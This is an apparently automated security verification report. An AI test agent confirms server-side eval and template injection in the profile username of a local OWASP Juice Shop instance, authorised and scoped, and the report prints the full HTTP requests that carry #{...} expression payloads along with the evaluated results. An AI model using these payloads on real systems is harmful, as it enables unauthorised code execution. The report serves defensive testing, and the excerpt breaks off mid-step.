# Verification report

- **Target:** http://127.0.0.1:32768 (local) · build unknown
- **Assessment:** /home/runner/work/appsec-analyzer-test/appsec-analyzer-test/results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.yaml · [the Analyzer's report](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html)
- **Run:** 2026-12-21 13:45 UTC · AppSec Verifier 0.1.0a1 (c9c5d3d9, 2026-12-21) · model claude-sonnet-5 · effort low
- **Mode:** intrusive, writes allowed; what the test created stays on the target
- **Scope:** scope file of appsec-analyzer-test suite
- **Authorisation:** confirmed (ci-flag) at 2026-12-21 13:45 UTC
- **Evidence:** the proofs of concept and screenshots may show target data; review before sharing.

## This run

- **Coverage** 3/3 scheduled findings started (100%)
- **Undecided** 1 other (by attempt)
- **Test agent** 25 model calls · 180.15s · $0.7913 at API prices
- **Technical QA** 1 model call · 7.65s · $0.0658 at API prices
- **Presentation** 3 model calls · 37.45s · $0.2682 at API prices
- **Evidence QA** 2 model calls · 5.79s · $0.2316 at API prices

## Summary

🟥 **2 verified** · 🟨 1 undecided · 3 of 110 findings selected · no rating changed

**Confirmed by assessment severity** 1 critical · 1 high

**Coverage by category**

| Category | Selected | Tested | Verified | Negative | Undecided | Blocked | Other untested |
| --- | --- | --- | --- | --- | --- | --- | --- |
| Code injection | 2 | 2 | 1 | 0 | 1 | 0 | 0 |
| Template injection | 1 | 1 | 1 | 0 | 0 | 0 | 0 |

Negative covers tests that did not reproduce the weakness or were blocked by a control. Blocked findings lacked prerequisites or write permission. Verified includes findings shown without exploit.

### Code injection · 1 of 2 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-008](#t-008) · Server-side eval of user profile username — routes/userProfile.ts:65 | 🔴 Critical | Each control's freshly computed result appeared in its own answer. |
| 🟨 Undecided | [T-050](#t-050) · Stored username evaluated with eval in profile page — routes/userProfile.ts:65 | 🟠 High | Agent's assessment: Source confirms eval sink at userProfile.ts:65 gated by isChallengeEnabled(usernameXssChallenge) and requiring username matching #{...}. |

### Template injection · 1 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-035](#t-035) · Input compiled as template source — routes/userProfile.ts:90 | 🟠 High | Each control's freshly computed result appeared in its own answer. |

🟥 verified, also without exploit · 🟧 undecided with supporting evidence · 🟨 undecided · ⬜ not verified: the tested requests did not show the weakness, which does not mean it is absent · ▫ not tested. Severity as in the assessment: 🔴 Critical, 🟠 High, 🟡 Medium, 🟢 Low.

## Tested findings

### Code injection

<a id="t-008"></a>
#### 🟥 T-008 · Server-side eval of user profile username — routes/userProfile.ts:65

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-95 · injection | not-reviewed | 2026-12-21 13:46 UTC | [F-008](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-008) |

**What the test showed:** Eval injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 37, 47: 302; baseline input, read with /profile, steps 38, 48: 200; true condition, steps 39, 43, 49, 53: 302, the same answer; true condition, read with /profile, steps 40, 44, 50, 54: its result returned; false condition, steps 41, 45, 51, 55: 302, the same answer; false condition, read with /profile, steps 42, 46, 52, 56: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /profile` | account-1 | 302, 30 bytes |
| 4 | `GET /profile` | account-1 | 200, 5126 bytes |
| 5 | `POST /profile` | account-1 | 302, 30 bytes |
| 6 | `GET /profile` | account-1 | 200, 5124 bytes |
| 7 | `POST /profile` | account-1 | 302, 30 bytes |
| 8 | `GET /profile` | account-1 | 200, 5126 bytes |
| 9 | `POST /profile` | account-1 | 302, 30 bytes |
| 10 | `GET /profile` | account-1 | 200, 5124 bytes |
| 11 | `POST /profile` | account-1 | 302, 30 bytes |
| 12 | `GET /profile` | account-1 | 200, 5129 bytes |
| 13 | `POST /profile` | account-1 | 302, 30 bytes |
| 14 | `GET /profile` | account-1 | 200, 5127 bytes |
| 15 | `POST /profile` | account-1 | 302, 30 bytes |
| 16 | `GET /profile` | account-1 | 500, 1044 bytes |
| 17 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 37 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-1.png](evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-1.png)

![Evidence image evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-2.png](evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-008-5117ad971d4ab2ce-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 47, 48, 49, 50, 51, 52, 53, 54, 55, 56.

```text
Test agent's account: An attacker sets their profile username to a Pug/JS expression like #{7259*1871} via POST /profile. On the next GET /profile the server evaluates this expression server-side with eval() and renders the numeric result (13581589) in place of the username, proving arbitrary JavaScript execution controlled by the attacker-supplied username.
```

**Normal request · step 37** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to a plain baseline value
```

```http
POST /profile HTTP/1.1

email=vrf4b15d0a3@test.com&username=vrf4b15d0a3_user

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Normal request · step 38** · `GET /profile` as account-1 → 200, 5122 bytes

```text
Test agent: GET profile page with baseline username, no evaluation marker present
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title>
```

**Attack · step 39** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to #{7259*1871} expression
```

```http
POST /profile HTTP/1.1

email=vrf4b15d0a3@test.com&username=#{7259*1871}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 40** · `GET /profile` as account-1 → 200, 5109 bytes

```text
Test agent: GET profile shows evaluated product 13581589 instead of username
Verifier's observation: its result returned
⟦13581589⟧: Exact product of 7259*1871, proving server-side eval of attacker-supplied usern…
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦13581589⟧</p>
```

**Attack · step 41** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to #{7259+1871} expression (false/control branch)
```

```http
POST /profile HTTP/1.1

email=vrf4b15d0a3@test.com&username=#{7259+1871}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Control · step 42** · `GET /profile` as account-1 → 200, 5105 bytes

```text
Test agent: GET profile shows evaluated sum 9130, differing from multiplication result
Verifier's observation: its result returned
⟦9130⟧: Exact sum of 7259+1871, distinguishing from multiplication result, repeated for…
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦9130⟧</p>
```

**Attack · step 43** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second true-condition expression #{7259*1872}
```

```http
POST /profile HTTP/1.1

email=vrf4b15d0a3@test.com&username=#{7259*1872}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 44** · `GET /profile` as account-1 → 200, 5109 bytes

```text
Test agent: GET profile shows evaluated product 13588848
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">13588848</p>
```

**Attack · step 45** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second false-condition expression #{7259+1872}
```

```http
POST /profile HTTP/1.1

email=vrf4b15d0a3@test.com&username=#{7259+1872}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Control · step 46** · `GET /profile` as account-1 → 200, 5105 bytes

```text
Test agent: GET profile shows evaluated sum 9131
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">9131</p>
```

**Normal request · step 47** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: email=vrf4b15d0a3@test.com
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦email=vrf4b15d0a3%40test.com⟧&username=⟦vrf4b15d0a3_user⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Normal request · step 48** (baseline input, read with /profile) · `GET /profile` as account-1 → 200, 5122 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8

⟦<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title><meta charset="utf-8"><meta name="description" content=""><meta name="keywords" content=""><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="icon" type="image/x-icon"⟧ href="./assets/public/favicon_js.ico"><link rel="stylesheet" href="/vendor/beercss/beer.min.css"><link rel="stylesheet" href="/vendor/material-icons/material-icons.css"><link rel="stylesheet" href="./assets/public/css/roboto.css" type="text/css"><link rel="stylesheet" href="./assets/public/css/userProfile.css" type="text/css"><script type="module" src="/vendor/beercss/beer.min.js"></script><style>body { background: #303030 !important; color: #FFFFFF !important; }
article { background: #3e3e3e !important; }
button.fill { background-color: #4f6f7a !important; color: #FFFFFF !important; }
.profile-field label { color: #FFFFFF !important; font-size: 13px !important; display: block !important; margin-bottom: 4px; }
.profile-field
[…] excerpt; full record in HAR
```

**Attack · step 49** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{7259*1871}
input, decoded: email=vrf4b15d0a3@test.com
Compared with the normal request in step 37: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦email=vrf4b15d0a3%40test.com⟧&username=⟦%23%7B7259%2A1871%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 50** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5109 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 38: same status 200; the answer differs (5122 → 5109 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦13581589⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 51** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{7259+1871}
input, decoded: email=vrf4b15d0a3@test.com
Compared with the normal request in step 37: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦email=vrf4b15d0a3%40test.com⟧&username=⟦%23%7B7259%2B1871%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 52** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5105 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 38: same status 200; the answer differs (5122 → 5105 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦9130⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**Attack · step 53** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{7259*1872}
input, decoded: email=vrf4b15d0a3@test.com
Compared with the normal request in step 37: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦email=vrf4b15d0a3%40test.com⟧&username=⟦%23%7B7259%2A1872%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 54** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5109 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 38: same status 200; the answer differs (5122 → 5109 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦13588848⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 55** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{7259+1872}
input, decoded: email=vrf4b15d0a3@test.com
Compared with the normal request in step 37: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦email=vrf4b15d0a3%40test.com⟧&username=⟦%23%7B7259%2B1872%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 56** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5105 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 38: same status 200; the answer differs (5122 → 5105 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦9131⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5122 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5109 B · 200, 5105 B

the agent said: "Username set to #{expr} via POST /profile is eval()'d server-side on GET /profile, reflecting the arithmetic result in the rendered page."
```

</details>

Cross-run key `routes/userprofile.ts|code-eval` · files: `evidence/T-008-5117ad971d4ab2ce-exchanges.json`, `evidence/T-008-5117ad971d4ab2ce-poc.har`, `evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-1.png`, `evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-2.png` · [test details](#details-t-008)

<a id="t-050"></a>
#### 🟨 T-050 · Stored username evaluated with eval in profile page — routes/userProfile.ts:65

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-94 · injection | clear | 2026-12-21 13:48 UTC | [F-050](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-050) |

**Why not confirmed:** Agent's assessment: Source confirms eval sink at userProfile.ts:65 gated by isChallengeEnabled(usernameXssChallenge) and requiring username matching #{...}.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 8 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| **9** | `GET /profile` | account-1 | 200, 5105 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-050-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Step 9** · `GET /profile` as account-1 → 200, 5105 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

Visible text: OWASP Juice Shop arrow_back Back OWASP Juice Shop User Profile 9131 File Upload: Upload Picture or Image URL: Link Image Email: Role: diamond Become a deluxe member Username: Set Username
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input as code.
- **Test** — Recorded 2 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: Source confirms eval sink at userProfile.ts:65 gated by isChallengeEnabled(usernameXssChallenge) and requiring username matching #{...}.

Cross-run key `routes/userprofile.ts|code-eval` · files: `evidence/T-050-poc.har`, `evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-1.png` · [test details](#details-t-050)

### Template injection

<a id="t-035"></a>
#### 🟥 T-035 · Input compiled as template source — routes/userProfile.ts:90

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-1336 · injection | not-reviewed | 2026-12-21 13:50 UTC | [F-035](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-035) |

**What the test showed:** Template injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 42, 52: 302; baseline input, read with /profile, steps 43, 53: 200; true condition, steps 44, 48, 54, 58: 302, the same answer; true condition, read with /profile, steps 45, 49, 55, 59: its result returned; false condition, steps 46, 50, 56, 60: 302, the same answer; false condition, read with /profile, steps 47, 51, 57, 61: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 6 | `POST /profile` | account-1 | 302, 30 bytes |
| 7 | `GET /profile` | account-1 | 200, 5134 bytes |
| 8 | `POST /profile` | account-1 | 302, 30 bytes |
| 9 | `GET /profile` | account-1 | 200, 5132 bytes |
| 10 | `POST /profile` | account-1 | 302, 30 bytes |
| 11 | `GET /profile` | account-1 | 200, 5134 bytes |
| 12 | `POST /profile` | account-1 | 302, 30 bytes |
| 13 | `GET /profile` | account-1 | 200, 5132 bytes |
| 14 | `POST /profile` | account-1 | 302, 30 bytes |
| 15 | `GET /profile` | account-1 | 200, 5137 bytes |
| 16 | `POST /profile` | account-1 | 302, 30 bytes |
| 17 | `GET /profile` | account-1 | 200, 5135 bytes |
| 18 | `POST /profile` | account-1 | 302, 30 bytes |
| 19 | `GET /profile` | account-1 | 500, 1044 bytes |
| 20 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 37 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-035-input-compiled-as-template-source-http-1.png](evidence/T-035-input-compiled-as-template-source-http-1.png)

![Evidence image evidence/T-035-input-compiled-as-template-source-http-2.png](evidence/T-035-input-compiled-as-template-source-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-035-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 52, 53, 54, 55, 56, 57, 58, 59, 60, 61.

```text
Test agent's account: An attacker set their own username to a template injection payload (#{...}) via POST /profile; the server evaluated the embedded JavaScript expression with eval() and the profile page displayed the computed arithmetic result instead of literal text, proving server-side code execution.
```

**Normal request · step 42** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Baseline username set without injection
```

```http
POST /profile HTTP/1.1

username=vrf5ee9a5dd_baseline

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8
```

**Normal request · step 43** · `GET /profile` as account-1 → 200, 5130 bytes

```text
Test agent: Baseline profile page shows literal username
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8
```

**Attack · step 44** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Username set to vrf5ee9a5dd#{4024*6355}
```

```http
POST /profile HTTP/1.1

username=vrf5ee9a5dd#{4024*6355}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8
```

**Outcome · step 45** · `GET /profile` as account-1 → 200, 5132 bytes

```text
Test agent: Profile page reflects evaluated product 25572520, not the literal expression
Verifier's observation: its result returned
⟦\vrf5ee9a5dd25572520⟧: evaluated arithmetic result, not literal input
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

⟦\vrf5ee9a5dd25572520⟧</p>
```

**Attack · step 46** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Username set to vrf5ee9a5dd#{4024+6355} (different operator, false control)
```

```http
POST /profile HTTP/1.1

username=vrf5ee9a5dd#{4024+6355}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8
```

**Control · step 47** · `GET /profile` as account-1 → 200, 5129 bytes

```text
Test agent: Profile page reflects evaluated sum 10379, distinct from product result
Verifier's observation: its result returned
⟦\vrf5ee9a5dd10379⟧: different evaluated result for sum expression
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

⟦\vrf5ee9a5dd10379⟧</p>
```

**Attack · step 48** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second independent pair: username set to vrf5ee9a5dd#{4024*6356}
```

```http
POST /profile HTTP/1.1

username=vrf5ee9a5dd#{4024*6356}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8
```

**Outcome · step 49** · `GET /profile` as account-1 → 200, 5132 bytes

```text
Test agent: Profile page reflects evaluated product 25576544
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

\vrf5ee9a5dd25576544</p>
```

**Attack · step 50** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second pair false control: username set to vrf5ee9a5dd#{4024+6356}
```

```http
POST /profile HTTP/1.1

username=vrf5ee9a5dd#{4024+6356}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8
```

**Control · step 51** · `GET /profile` as account-1 → 200, 5129 bytes

```text
Test agent: Profile page reflects evaluated sum 10380
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

\vrf5ee9a5dd10380</p>
```

**Normal request · step 52** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrf5ee9a5dd_baseline⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Normal request · step 53** (baseline input, read with /profile) · `GET /profile` as account-1 → 200, 5130 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8

⟦<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title><meta charset="utf-8"><meta name="description" content=""><meta name="keywords" content=""><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="icon" type="image/x-icon"⟧ href="./assets/public/favicon_js.ico"><link rel="stylesheet" href="/vendor/beercss/beer.min.css"><link rel="stylesheet" href="/vendor/material-icons/material-icons.css"><link rel="stylesheet" href="./assets/public/css/roboto.css" type="text/css"><link rel="stylesheet" href="./assets/public/css/userProfile.css" type="text/css"><script type="module" src="/vendor/beercss/beer.min.js"></script><style>body { background: #303030 !important; color: #FFFFFF !important; }
article { background: #3e3e3e !important; }
button.fill { background-color: #4f6f7a !important; color: #FFFFFF !important; }
.profile-field label { color: #FFFFFF !important; font-size: 13px !important; display: block !important; margin-bottom: 4px; }
.profile-field
[…] excerpt; full record in HAR
```

**Attack · step 54** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrf5ee9a5dd#{4024*6355}
input, decoded: username=vrf5ee9a5dd#{4024*6355}
Compared with the normal request in step 42: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrf5ee9a5dd%23%7B4024%2A6355%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 55** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5132 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 43: same status 200; the answer differs (5130 → 5132 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrf5ee9a5dd⟦25572520⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 56** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
